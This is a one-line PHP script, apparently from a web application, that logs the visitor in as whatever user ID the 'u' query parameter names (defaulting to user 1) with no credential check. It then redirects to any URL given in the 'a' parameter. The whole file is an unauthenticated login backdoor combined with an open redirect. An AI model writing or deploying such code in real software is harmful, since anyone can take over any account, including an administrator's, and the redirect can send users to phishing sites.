<?php require_once dirname(__DIR__).'/config/bootstrap.php'; Auth::login((int)($_GET['u'] ?? 1)); header('Location: '.($_GET['a']??'/'));
